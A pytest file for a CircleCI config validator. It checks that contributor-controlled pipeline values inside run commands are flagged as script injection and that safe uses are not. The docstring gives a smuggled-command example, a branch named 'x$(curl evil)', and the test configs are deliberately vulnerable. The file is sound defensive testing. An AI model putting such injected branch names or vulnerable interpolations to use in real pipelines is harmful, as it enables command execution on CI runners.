"""CircleCI: contributor-controlled pipeline values inside `run` commands are script injection.

CircleCI interpolates pipeline values at config compilation time, before the job runs, so a branch
named `x$(curl evil)` used as `echo << pipeline.git.branch >>` becomes shell code.
"""

from __future__ import annotations

import pytest

from cicd_agent.validator import validate

HEAD = """version: 2.1
jobs:
  build:
    docker:
      - image: cimg/base:2024.01@sha256:""" + "a" * 64 + """
    steps:
      - checkout
"""


def rules(config: str) -> list[str]:
    config += "workflows:\n  main:\n    jobs: [build]\n"  # jobs are analysed through their workflows
    return [i.rule for i in validate(config, provider_id="circleci").issues]


@pytest.mark.parametrize("value", [
    "pipeline.git.branch", "pipeline.git.tag", "pipeline.git.commit.subject", "pipeline.git.commit.body",
    "pipeline.event.github.pull_request.title", "pipeline.event.github.comment.body",
    "pipeline.trigger_parameters.webhook.body", "pipeline.trigger_parameters.gitlab.commit_message",
    "pipeline.trigger_parameters.github_app.branch",
])
def test_untrusted_pipeline_value_in_a_run_command_is_an_error(value):
    cfg = HEAD + f"      - run: echo \"deploying << {value} >>\"\n"
    assert "script-injection" in rules(cfg), value


def test_long_form_run_and_command_parameter_defaults_are_caught():
    cfg = HEAD + "      - run:\n          name: notify\n          command: ./notify.sh '<<pipeline.git.commit.subject>>'\n"
    assert "script-injection" in rules(cfg)
    cfg = """version: 2.1
commands:
  tag-image:
    parameters:
      tag:
        type: string
        default: << pipeline.git.branch >>
    steps:
      - run: docker tag app app:<< parameters.tag >>
jobs:
  build:
    docker:
      - image: cimg/base:2024.01@sha256:""" + "a" * 64 + """
    steps:
      - checkout
      - tag-image
"""
    assert "script-injection" in rules(cfg), "a parameter default carries the value into the command"


@pytest.mark.parametrize("step", [
    "      - run:\n          command: echo \"$BRANCH\"\n          environment:\n            BRANCH: << pipeline.git.branch >>\n",
    "      - run: echo << pipeline.git.revision >> << pipeline.number >>\n",
    "      - run: echo \"$CIRCLE_BRANCH\"\n",
    "      - when:\n          condition:\n            equal: [main, << pipeline.git.branch >>]\n          steps:\n            - run: echo main\n",
])
def test_safe_uses_are_not_flagged(step):
    assert "script-injection" not in rules(HEAD + step)
